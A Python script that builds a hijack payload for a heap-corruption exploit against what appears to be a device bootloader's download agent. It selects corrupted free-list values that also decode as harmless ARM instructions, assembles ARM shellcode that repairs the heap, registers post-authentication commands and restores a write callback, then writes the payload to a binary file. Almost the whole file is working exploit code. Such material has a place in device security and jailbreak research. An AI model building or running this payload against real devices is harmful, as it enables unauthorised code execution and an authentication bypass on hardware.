#!/usr/bin/env python3
"""Build the L1 hijack payload (payload chunk for SET-FLASH-POLICY ReadHostFile).

Layout after the DA's free() (buf = 0x4007540c):
  0x40075400 = X            (payload[0:4] via chunk linkA)   <- write#1 target: X+4
  0x40075404 = Y            (payload[4:8] via chunk linkB)   <- write#2 target: Y
  0x40075408 = S + 0xC                                     (free block size)
  0x4007540c = 0, 0x40075410 = 0, 0x40075414 = S            (word 3,4,5)
  0x40075418 = B 0x40076000                                 (word 6 = payload[12:16])
  0x40076000 = shellcode (payload[0xBF4:])
Shellcode: r7=0, repair free list head<->0x40075400, FUN_4000170c(), restore write
callback 0x4006263c=0x40009af0, send CMD:END reply via 0x40009af0, return.
"""
import struct, sys
from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM, CS_MODE_LITTLE_ENDIAN

md = Cs(CS_ARCH_ARM, CS_MODE_ARM | CS_MODE_LITTLE_ENDIAN)
ALLOWED_RD = {"r0", "r1", "r2", "r3", "r5", "r12"}
BAD_MN = {"ldr", "str", "ldrb", "strb", "ldrh", "strh", "ldm", "stm", "push", "pop",
          "b", "bl", "bx", "blx", "swi", "svc", "mul", "mla", "mls", "sdiv", "udiv",
          "clz", "ldrsh", "ldrsb", "mrs", "msr", "movw", "movt"}

def dis(w):
    i = list(md.disasm(struct.pack("<I", w), 0))
    return (i[0].mnemonic + " " + i[0].op_str) if i else "?"

def ok_word(w):
    i = list(md.disasm(struct.pack("<I", w), 0))
    if not i:
        return None
    s = i[0]
    mn = s.mnemonic
    base = mn[:-1] if mn.endswith("s") and mn not in ("mrs",) else mn
    if base in BAD_MN:
        return None
    if "pc" in s.op_str or "sp" in s.op_str or "lr" in s.op_str:
        return None
    ops = [o.strip() for o in s.op_str.split(",")]
    if not ops:
        return None
    if ops[0] not in ALLOWED_RD:
        return None
    return s.mnemonic + " " + s.op_str

X = 0x40062638                      # -> *(X+4)=*(0x4006263c)=0x40075400 (write cb)
print("word0 X", hex(X), "->", dis(X))

# choose S (both S and S+0xC harmless) and Y (heap addr, harmless)
S = None
for cand in range(0x01000000, 0x31000000, 4):
    if ok_word(cand) and ok_word(cand + 0xC):
        S = cand
        break
Y = 0x400674e0   # free-list sentinel (andmi r7,r6,r0,ror #9 -> only r7, reset later)
print("chosen S", hex(S), "->", dis(S), "| S+0xC", dis(S + 0xC))
print("chosen Y", hex(Y), "->", dis(Y))
if S is None or Y is None:
    sys.exit("no S/Y found")

# ---- shellcode (ARM) ----
SC_OFF = 0x340          # shellcode offset from C (past FUN_4000170c's 23*0x20 allocs)
SC = 0x40075400 + SC_OFF
words = {}
def ins(addr, w):
    words[addr] = w

lit = {}
def add_lit(value, name):
    lit[name] = value
    return value

lits = [0x400674e0, 0x40075400, 0x4000170c, 0x4006263c, 0x40009af0, 0x400674d4, 0x4000da04]

addr = SC
def emit_ins(w):
    global addr
    words[addr] = w
    addr += 4
def emit_ldr(rd, lit_value):
    """ldr rd, =lit_value (literal emitted in the .ltorg area later)"""
    global addr
    # find or add literal
    if lit_value not in lits:
        lits.append(lit_value)
    words[addr] = ("LDR_LIT", rd, lit_value)
    addr += 4

emit_ins(0xE92D4010)   # push {r4, lr}
emit_ins(0xE3A07000)   # mov r7, #0
# position-independent chunk address: r2 = C = (this insn addr + 8) - const
add_addr = addr
emit_ins(0xE28F2000)   # add r2, pc, #0          ; r2 = add_addr + 8
sub_const = (add_addr + 8) - (SC - SC_OFF)
emit_ldr(3, sub_const)
emit_ins(0xE0422003)   # sub r2, r2, r3          ; r2 = C (chunk address)
emit_ldr(0, 0x400674e0)  # ldr r0, =head
emit_ins(0xE5802000)   # str r2, [r0]        ; head.linkA = C
emit_ins(0xE5802004)   # str r2, [r0, #4]    ; head.linkB = C
emit_ins(0xE5820000)   # str r0, [r2]        ; C.linkA = head
emit_ins(0xE5820004)   # str r0, [r2, #4]    ; C.linkB = head
emit_ldr(2, 0x4006263c)
emit_ldr(1, 0x40009af0)
emit_ins(0xE5821000)   # str r1, [r2]        ; restore write callback first
emit_ldr(3, 0x4000170c)
emit_ins(0xE12FFF33)   # blx r3              ; register the 23 post-auth commands
emit_ldr(0, 0x400674d4)
emit_ins(0xE5900000)   # ldr r0, [r0]        ; buf
emit_ins(0xE3A01808)   # mov r1, #0x80000
emit_ldr(3, 0x4000da04)
emit_ins(0xE12FFF33)   # blx r3              ; strlen(buf, 0x80000)
emit_ins(0xE2801001)   # add r1, r0, #1
emit_ldr(0, 0x400674d4)
emit_ins(0xE5900000)   # ldr r0, [r0]
emit_ldr(3, 0x40009af0)
emit_ins(0xE12FFF33)   # blx r3              ; write(buf, len)  = send reply
emit_ins(0xE8BD8010)   # pop {r4, pc}        ; back to 0x4000a688

# literal pool after the code
lit_base = addr
assert lit_base % 4 == 0
lit_addr = {}
for i, v in enumerate(lits):
    lit_addr[v] = lit_base + 4 * i

# resolve LDR_LIT
for a, w in list(words.items()):
    if isinstance(w, tuple):
        _, rd, v = w
        pc = a + 8
        imm = lit_addr[v] - pc
        assert 0 < imm < 4096 and imm % 4 == 0, (hex(a), hex(v), imm)
        words[a] = 0xE59F0000 | (rd << 12) | imm

# verify
print("shellcode:", len([a for a in words if a < lit_base]) // 4, "ins,", len(lits), "lits")
for a in sorted(words):
    print(hex(a), "%08x" % words[a], dis(words[a]))

# ---- payload ----
PAYLOAD_LEN = 0x400      # keep the heap spill small (chunk 0x400) yet clear of the allocs
BASE = 0x4007540c
payload = bytearray(PAYLOAD_LEN)
def put(addr, data):
    off = addr - BASE
    payload[off:off + len(data)] = data

# node fields (consumed by free before the code runs)
put(0x4007540c, struct.pack("<III", X, Y, S))
# B at 0x40075418 (= word 6) -> SC (C + SC_OFF)
b_off = (0x40075400 + SC_OFF - (0x40075418 + 8)) >> 2
assert 0 <= b_off < (1 << 24)
put(0x40075418, struct.pack("<I", 0xEA000000 | b_off))
# literal area of the header: 0x4007541c (word7) gets overwritten by write#2 if Y... no: Y is 0x40076xxx
# shellcode
for a, w in words.items():
    put(a, struct.pack("<I", w))
for v, a in lit_addr.items():
    put(a, struct.pack("<I", v))

out = sys.argv[1] if len(sys.argv) > 1 else "brom_da_test/l1_hijack_payload.bin"
open(out, "wb").write(payload)
print("wrote", out, len(payload))
print("X=%#x Y=%#x S=%#x -> malloc size S+0xC=%#x" % (X, Y, S, S + 0xC))
